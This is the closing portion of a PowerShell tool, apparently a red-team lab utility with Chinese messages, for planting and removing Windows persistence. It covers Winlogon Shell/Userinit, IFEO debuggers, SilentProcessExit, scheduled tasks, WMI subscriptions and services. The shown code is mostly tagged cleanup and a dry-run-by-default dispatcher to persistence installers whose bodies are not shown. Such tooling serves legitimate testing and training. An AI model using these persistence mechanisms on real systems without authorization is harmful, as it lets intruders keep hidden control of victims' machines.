    $wk = 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon'
    $bk = Get-WinlogonBackupPath
    if ($script:IsAdmin -or $script:IsSystem) {
        if (Test-Path $bk) {
            Invoke-Action ('从备份还原 Winlogon：' + $bk) {
                $j = Get-Content -Path $bk -Raw | ConvertFrom-Json
                if ($j.Shell)    { Set-ItemProperty -Path $wk -Name Shell    -Value $j.Shell    -Type String }
                if ($j.Userinit) { Set-ItemProperty -Path $wk -Name Userinit -Value $j.Userinit -Type String }
                Remove-Item $bk -Force
                $bkdir = Split-Path -Parent $bk
                if ((Test-Path $bkdir) -and -not (Get-ChildItem $bkdir -Force -ErrorAction SilentlyContinue)) { Remove-Item $bkdir -Force }
            } | Out-Null
        } else {
            Invoke-Action '无备份 → 按默认值净化 Shell/Userinit（只保留 explorer.exe 与 userinit.exe）' {
                Set-ItemProperty -Path $wk -Name Shell -Value 'explorer.exe' -Type String
                Set-ItemProperty -Path $wk -Name Userinit -Value 'C:\Windows\system32\userinit.exe,' -Type String
            } | Out-Null
            Write-Note '无备份时按默认值硬还原：若目标机 Shell 被业务改造过，先手工 reg query 核对再执行。'
        }
    } else {
        Write-Note '未提升：跳过 HKLM\...\Winlogon'
    }

    Write-Host '--- IFEO / SilentProcessExit ---' -ForegroundColor Cyan
    foreach ($t in $script:IfeoTargets) {
        $k = Join-Path $script:IfeoRoot $t
        try {
            $d = (Get-ItemProperty -Path $k -Name Debugger -ErrorAction Stop).Debugger
            if (Test-TagMatch $d $Name) {
                Invoke-Action ('reg delete "HKLM\...\Image File Execution Options\' + $t + '" /v Debugger /f') {
                    Remove-ItemProperty -Path $k -Name Debugger -Force -ErrorAction Stop
                } | Out-Null
            }
        } catch { }
        $k2 = Join-Path $script:SpeRoot $t
        try {
            $m = (Get-ItemProperty -Path $k2 -Name MonitorProcess -ErrorAction Stop).MonitorProcess
            if (Test-TagMatch $m $Name) {
                Invoke-Action ('Remove-Item -Recurse "' + $k2 + '"') {
                    Remove-Item -Path $k2 -Recurse -Force -ErrorAction Stop
                } | Out-Null
            }
        } catch { }
    }

    Write-Host '--- Scheduled Tasks ---' -ForegroundColor Cyan
    try {
        $csv = & schtasks.exe /query /fo csv /nh 2>$null
        foreach ($line in $csv) {
            if ([string]::IsNullOrWhiteSpace($line)) { continue }
            if (Test-TagMatch $line $Name) {
                $tn = ($line -split '","')[0].TrimStart('"')
                if ([string]::IsNullOrWhiteSpace($tn)) { continue }
                Invoke-Action ('schtasks.exe /delete /tn "' + $tn + '" /f') { & schtasks.exe /delete /tn $tn /f | Out-Null } | Out-Null
            }
        }
    } catch { Write-Skip '  schtasks 不可用' }

    Write-Host '--- WMI subscription（顺序 Binding -> Consumer -> Filter）---' -ForegroundColor Cyan
    foreach ($cls in @('__FilterToConsumerBinding','CommandLineEventConsumer','__EventFilter')) {
        try {
            $objs = Get-WmiObject -Namespace 'root/subscription' -Class $cls -ErrorAction Stop
            foreach ($o in $objs) {
                $nm = $o.Name
                $hit = $false
                if (Test-TagMatch $nm $Name) { $hit = $true }
                if (-not $hit -and $cls -eq 'CommandLineEventConsumer') {
                    if (Test-TagMatch $o.CommandLineTemplate $Name) { $hit = $true }
                }
                if ($hit) {
                    if ($cls -eq '__FilterToConsumerBinding' -and [string]::IsNullOrEmpty($nm)) {
                        # Binding 的 Name 为空，靠 Filter/Consumer 引用号匹配
                        $fref = [string]$o.Filter
                        $cref = [string]$o.Consumer
                        if ((Test-TagMatch $fref $Name) -or (Test-TagMatch $cref $Name)) { $hit = $true } else { $hit = $false }
                    }
                    if ($hit) {
                        $o2 = $o
                        Invoke-Action ('Remove-WmiObject ' + $cls + ' ' + $nm) { $o2 | Remove-WmiObject } | Out-Null
                    }
                }
            }
        } catch { Write-Skip ('  ' + $cls + ' 不可读（需管理员）') }
    }

    Write-Host '--- Services ---' -ForegroundColor Cyan
    try {
        $svcs = Get-Service | Where-Object { $_.Name -like ('*' + $Name + '*') -or $_.DisplayName -like ('*' + $Name + '*') }
        foreach ($s in $svcs) {
            $sn = $s.Name
            Invoke-Action ('sc.exe stop ' + $sn + ' ; sc.exe delete ' + $sn) {
                & sc.exe stop $sn | Out-Null
                Start-Sleep -Seconds 2
                & sc.exe delete $sn | Out-Null
            } | Out-Null
            Invoke-Action ('reg delete "HKLM\SYSTEM\CurrentControlSet\Services\' + $sn + '" /f') {
                Remove-Item -Path ('HKLM:\SYSTEM\CurrentControlSet\Services\' + $sn) -Recurse -Force -ErrorAction SilentlyContinue
            } | Out-Null
        }
    } catch { Write-Skip '  Get-Service 失败' }

    Write-Note '清理后自检：.\win-persist.ps1 -List -Name <tag>；再跑 verify.ps1 看有没有残留非基线项。'
}

# ═════════════════════════════ 主流程 ═════════════════════════════
Test-Privilege

if ($Help -or ($Rest -contains '--help') -or ($Rest -contains '/?') -or ($Rest -contains '-help')) {
    Show-Help
    return
}

if (-not $Method -and -not $List -and -not $Remove) {
    Show-Help
    return
}

Write-Host ('== win-persist ==  tag=' + $Name + '  权限=' + (Get-PrivilegeLabel) + '  模式=' + $(if ($Execute) { 'EXECUTE' } else { 'DRY-RUN' })) -ForegroundColor Cyan
if (-not $Execute) { Write-Dry '默认 dry-run：下面只打印命令，加 -Execute 才真写。' }

if ($List)   { Invoke-ListAll }
if ($Remove) { Invoke-RemoveAll }

if ($Method) {
    switch ($Method) {
        'Run'      { Invoke-PersistRun }
        'Winlogon' { Invoke-PersistWinlogon }
        'IFEO'     { Invoke-PersistIfeo }
        'Schtask'  { Invoke-PersistSchtask }
        'WMI'      { Invoke-PersistWmi }
        'Service'  { Invoke-PersistService }
    }
    if (-not $Execute) { Write-Note '本次为 dry-run，未做任何写入。' }
}
